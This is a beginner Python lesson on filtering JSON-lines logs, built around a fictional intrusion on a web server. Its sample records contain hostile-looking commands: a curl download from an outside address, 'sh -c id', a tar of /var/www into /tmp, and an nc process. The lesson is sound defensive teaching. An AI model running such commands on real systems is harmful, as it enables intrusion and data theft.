## From a Blank File: Read, Parse, Keep

### Advance Organizer

**Goal.** Starting from an empty file, write a short Python program that reads log records one line at a time and keeps those that pass two tests. It must not crash when a record lacks a field.

**What you bring**

- **ch00.it01, A Log Line Is a Witness Statement:** a record is one source's account of an event, and it tells you only what that source saw and chose to write down.
- **Reading a short, commented program:** you can follow code line by line. This unit asks you to produce it.

**When to use this procedure.** You have more log lines than you can comfortably read, and you can say what you want as tests on named fields.

**The raw material.** Save these six lines as `events.jsonl`. They are invented for teaching, and the IP addresses come from ranges reserved for documentation.

```json
{"time":"2026-03-14T02:11:07Z","source":"process","host":"web01","pid":4120,"ppid":811,"uid":33,"program":"sh","command":"sh -c id"}
{"time":"2026-03-14T02:11:09Z","source":"process","host":"web01","pid":4133,"ppid":4120,"uid":33,"program":"curl","command":"curl -o /tmp/u http://203.0.113.9/u"}
{"time":"2026-03-14T02:12:40Z","source":"cloud","principal":"web01-role","action":"AssumeRole","ip":"203.0.113.9","result":"success"}
{"time":"2026-03-14T02:13:02Z","source":"egress","host":"web01","dest_ip":"203.0.113.9","dest_port":443,"bytes_out":48211}
{"time":"2026-03-14T02:14:15Z","source":"process","host":"web01","pid":4150,"ppid":1,"program":"cron","command":"cron -f"}
{"time":"2026-03-14T02:15:00Z","source":"process","host":"web01","pid":990,"ppid":1,"uid":0,"program":"sshd","command":"sshd -D"}
```

Three witnesses are speaking here:

- **process:** a program running on a Linux machine.
- **cloud:** a request made to a cloud provider. `AssumeRole` means an identity is asking to take on a role's permissions for a while.
- **egress:** traffic leaving your network. Port 443 traffic is normally encrypted, so this record shows who was contacted and how much was sent, but not what was said.

This format is called **JSON lines**: each line is one complete record, written as `"name": value` pairs inside `{ }`. Text values have quotes around them and numbers do not.

> [!question] Entry Prediction  
> User ID 33 is the web server account (`www-data`) on Debian and Ubuntu systems. Someone writes this to find what that account did:
>
> 
>
```python
import json

with open("events.jsonl") as f:
    for line in f:
        record = json.loads(line)   # turn the text into named fields
        if record["uid"] == 33:
            print(record["time"], record["source"])
```
>
> How many lines does it print, and what happens after that?

> [!check]- Answer & Why  
> It prints **two** lines, then stops with `KeyError: 'uid'`.
>
> Line 3 is a cloud record. A cloud request has no Linux user ID, so it has no `uid` field. Asking for `record["uid"]` demands a field that is not there, and Python halts. Lines 4, 5 and 6 are never read.
>
> Testing `source` first would not fix it. The crash would only move to line 5, a process record that also lacks `uid`. **You cannot assume that every record carries every field, even among records from the same source.**

### Conceptual Why + Worked Example

Reading code and writing it are different skills. When you read, the page reminds you of each step. When you write, you must recall the steps yourself. So begin every blank file by writing the plan as comments (lines starting with `#`, which Python ignores):

```python
# 1. open the file
# 2. take one line at a time
# 3. turn the line into named fields
# 4. keep it if both tests pass
```

<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 720 250" role="img" style="max-width:100%;height:auto;font-family:sans-serif">  
<title>Read, parse, keep: one decision per line (svg_diagram)</title>  
<rect x="0" y="0" width="720" height="250" rx="8" fill="`#ffffff`" />  
<g fill="`#eef2ff`" stroke="`#334155`" stroke-width="1.5"><rect x="10" y="70" width="120" height="56" rx="6" /><rect x="175" y="70" width="120" height="56" rx="6" /><rect x="385" y="70" width="115" height="56" rx="6" /><rect x="545" y="70" width="165" height="56" rx="6" /><rect x="545" y="175" width="165" height="48" rx="6" /></g>  
<g fill="`#0f172a`" font-size="13" text-anchor="middle"><text x="70" y="94">events.jsonl</text><text x="70" y="112">many lines</text><text x="235" y="94">line</text><text x="235" y="112">one piece of text</text><text x="442" y="94">record</text><text x="442" y="112">dictionary</text><text x="627" y="94">filter condition</text><text x="627" y="112">both tests true?</text><text x="627" y="204">print the line</text></g>  
<g stroke="`#334155`" stroke-width="1.5" fill="none" marker-end="url(#arr1)"><path d="M130,98 H175" /><path d="M295,98 H385" /><path d="M500,98 H545" /><path d="M627,126 V175" /><path d="M627,70 V35 H235 V70" /><path d="M545,199 H235 V126" /></g>  
<g fill="`#334155`" font-size="12" text-anchor="middle"><text x="152" y="90">for</text><text x="340" y="90">json.loads</text><text x="430" y="28">no: take the next line</text><text x="648" y="154">yes</text><text x="390" y="192">then take the next line</text></g>  
</svg>

#### Idea 1: Loop over input lines

A **loop** repeats a block of code. `for line in f:` runs the indented block once for each line of the open file `f`, with `line` holding that line's text. *Indented* means pushed to the right with spaces, which is how Python knows what belongs inside the loop.

**Why one line at a time?** Each line is a complete record, so you can decide about it on its own. The program also avoids holding the whole file in memory, which matters when logs are very large.

#### Idea 2: A dictionary parsed from a JSON line

At first, `line` is only text. Python cannot ask that text for its user ID. `json.loads(line)` **parses** it (reads its structure) into a **dictionary**: a collection where you fetch each value by its field name.

| You write | Field present | Field absent |
| --- | --- | --- |
| `record["uid"]` | the value | program stops with `KeyError` |
| `record.get("uid")` | the value | `None`, Python's "no value" |

**Why `.get`?** Missing fields are normal in mixed logs. `None == 33` is simply false, so the loop carries on.

#### Idea 3: Filter condition

A **filter condition** is a true-or-false test that decides whether a record is kept. `==` means "equals", and `and` requires both sides to be true. If the left side is false, Python does not even check the right side.

#### The complete program

Save this as `keep.py`. The question is: **which records are from processes run by user ID 33?**

```python
import json                       # Python's built-in JSON reader
import sys                        # gives access to what you typed in the terminal

path = sys.argv[1]                # first word after the program name: the log file

with open(path, encoding="utf-8") as f:    # open the file; it closes by itself
    for line in f:                         # one line at a time
        if line.strip() == "":             # blank line? (strip trims spaces and line endings)
            continue                       # skip to the next line
        record = json.loads(line)          # text -> dictionary
        if record.get("source") == "process" and record.get("uid") == 33:
            print(line.strip())            # keep: show the original line
```

Run it in the folder holding both files (on some systems the command is `python` or `py`):

```bash
python3 keep.py events.jsonl
```

**Why these choices?**

- The file name comes from `sys.argv[1]`, so the same program works on another file without editing.
- The blank-line check exists because `json.loads` stops with an error on empty text.
- It prints the original line, not a rewritten one, so your evidence stays exactly as the source wrote it.

| Line | `source` is `"process"`? | `uid` is 33? | Kept? |
| --- | --- | --- | --- |
| 1 (`sh`) | yes | yes | **yes** |
| 2 (`curl`) | yes | yes | **yes** |
| 3 (cloud) | no | not checked | no |
| 4 (egress) | no | not checked | no |
| 5 (`cron`) | yes | no (`None`) | no |
| 6 (`sshd`) | yes | no (0) | no |

The two kept lines show the web server account starting a shell and then using `curl` to download a file. An investigator would want to look at both.

*[Inference] The outputs in this unit were traced by hand, not executed. Run each program to confirm them.*

#### One more guard: "greater than" tests

`.get` makes `==` safe, but not `>` or `<`. `None > 10000` stops the program with a `TypeError`, because Python cannot rank "no value" against a number. Check that the value exists first:

```python
size = record.get("bytes_out")
if size is not None and size > 10000:
```

Because `and` stops at the first false side, the comparison never runs on `None`.

### Faded Example

Save these as `flows.jsonl`. The third line is deliberately blank.

```json
{"time":"2026-03-14T02:13:02Z","source":"egress","host":"web01","dest_ip":"203.0.113.9","dest_port":443,"bytes_out":48211}
{"time":"2026-03-14T02:13:30Z","source":"egress","host":"web01","dest_ip":"198.51.100.20","dest_port":443,"bytes_out":912}

{"time":"2026-03-14T02:14:01Z","source":"egress","host":"web01","dest_ip":"203.0.113.9","dest_port":443}
{"time":"2026-03-14T02:14:44Z","source":"process","host":"web01","pid":4151,"ppid":4120,"uid":33,"program":"tar","command":"tar czf /tmp/a.tgz /var/www"}
```

> [!question] Fill the five blanks  
> Keep the **egress** records that sent **more than 10,000 bytes**. Then predict the output.
>
> 
>
```python
import json
import sys

path = sys.argv[1]

with open(path, encoding="utf-8") as f:
    for ______ in f:                          # (1)
        if line.strip() == "":
            ______                            # (2)
        record = ______                       # (3)
        size = record.______("bytes_out")     # (4)
        if record.get("source") == "egress" and ______:   # (5)
            print(line.strip())
```

> [!check]- Answer & Why
>
> 1. `line`: the rest of the loop refers to the current text by this name.
> 2. `continue`: a blank line has nothing to parse, so move on.
> 3. `json.loads(line)`: fields can be fetched only after the text becomes a dictionary.
> 4. `get`: one egress record has no `bytes_out`.
> 5. `size is not None and size > 10000`: the existence test must come **first** to protect the comparison.
>
> Only the first record (48,211 bytes) is printed. The record with no size is not kept, but that does **not** show it sent little data. This witness did not say how much.

### Boundary Conditions & Failure Modes

Some failures stop the program. The more dangerous ones run cleanly and give a misleading answer.

| Situation | What happens | What to do |
| --- | --- | --- |
| A line is cut off or garbled | Stops with `JSONDecodeError` | Inspect that line; do not quietly discard it |
| `!=` on a missing field | `None != 0` is true, so the record is kept | Require the field to exist first |
| `.get("uid", 0) == 0` (the `0` is a fallback used when the field is absent) | Every record without `uid` looks like root | Do not supply a fallback that passes your test |
| A number is stored as text, `"33"` | It never equals `33`; no error | Read some raw lines before writing tests |
| A field name is misspelled | Nothing matches; no error | Test with a record you know should be kept |
| A value sits inside another `{ }` | `.get` looks at the outer level only | Fetch the inner dictionary, then use `.get` on it |
| The export is one large JSON document, not one record per line | An error, or nothing matches | Check the format; AWS CloudTrail log files, for example, wrap records in a `Records` list |
| Output is sent with `> events.jsonl` | The terminal empties the input before the program reads it | Save to a new name: `> kept.jsonl` |

**A limit of the filter itself.** A test such as `dest_ip == "203.0.113.9"` finds that exact address only. It is useful for searching the incident in front of you, but weak as a lasting defense, because an intruder can switch to another address.

### Exit Check (Unassisted Problem & Transfer)

Close or scroll past the code above. Start each program from an empty file.

> [!question] Unassisted problem  
> DNS is the lookup that turns a name into an IP address. Write `lookups.py` to keep the **DNS** records from host **web01** in this file, which has one blank line.
>
> 
>
```json
{"time":"2026-03-14T02:11:08Z","source":"dns","host":"web01","query":"updates.example.net"}
{"time":"2026-03-14T02:11:30Z","source":"dns","host":"db01","query":"updates.example.net"}
{"time":"2026-03-14T02:12:00Z","source":"dns","query":"time.example.org"}

{"time":"2026-03-14T02:12:41Z","source":"egress","host":"web01","dest_ip":"203.0.113.9","dest_port":443,"bytes_out":1304}
```

> [!check]- Answer & Why
>
> 
>
```python
import json
import sys

with open(sys.argv[1], encoding="utf-8") as f:
    for line in f:
        if line.strip() == "":
            continue
        record = json.loads(line)
        if record.get("source") == "dns" and record.get("host") == "web01":
            print(line.strip())
```
>
> Only the first line is printed. The second is from `db01`, the third names no host, and the last is not DNS. Using `record["host"]` would have crashed on the third line.
>
> Your variable names may differ. Check for five things: a loop, a blank-line skip, a parse, `.get` for both fields, and `and`.

> [!question] Transfer: a request with a trap  
> A teammate asks, "Show me every process that was **not** run by root." Write the condition for this data, and decide what to tell your teammate about each record.
>
> 
>
```json
{"source":"process","pid":4120,"uid":33,"program":"sh"}
{"source":"process","pid":990,"uid":0,"program":"sshd"}
{"source":"process","pid":4190,"program":"nc"}
{"source":"cloud","principal":"web01-role","action":"AssumeRole","result":"success"}
```

> [!check]- Answer & Why  
> The tempting version is wrong:
>
> 
>
```python
record.get("source") == "process" and record.get("uid") != 0
```
>
> It keeps `nc`, because `None != 0` is true. That would claim `nc` was not run by root, and the record says no such thing.
>
> Require the field to exist:
>
> 
>
```python
uid = record.get("uid")
if record.get("source") == "process" and uid is not None and uid != 0:
```
>
> This keeps only `sh`. Report `nc` separately as **user unknown**, using `record.get("source") == "process" and uid is None`. Dropping it silently would hide a process your teammate may care about. The cloud record is not a process, so it is outside the question.

### Retention Anchors

**Decision trigger.** "Too many lines to read, and I can name the fields I care about" means write a filter.

**Recall from a blank file:** open → loop → skip blank → parse → test → print.

**Invariants**

- One line gives one record and one keep-or-skip decision.
- A missing value is not zero and not proof that something did not happen.
- The input file stays unchanged.

**Error traps**

| You see | Suspect |
| --- | --- |
| `KeyError` | Square brackets on a missing field |
| `TypeError` with `NoneType` | `>` or `<` without an existence check |
| `JSONDecodeError` | A blank or broken line, or a file that is not JSON lines |
| No output and no error | A misspelled name, wrong value type, or a test that is too narrow |
| Unexpected records kept | `!=` or a fallback value acting on a missing field |

**Next:** what to do when the lines you keep are still too many to read.
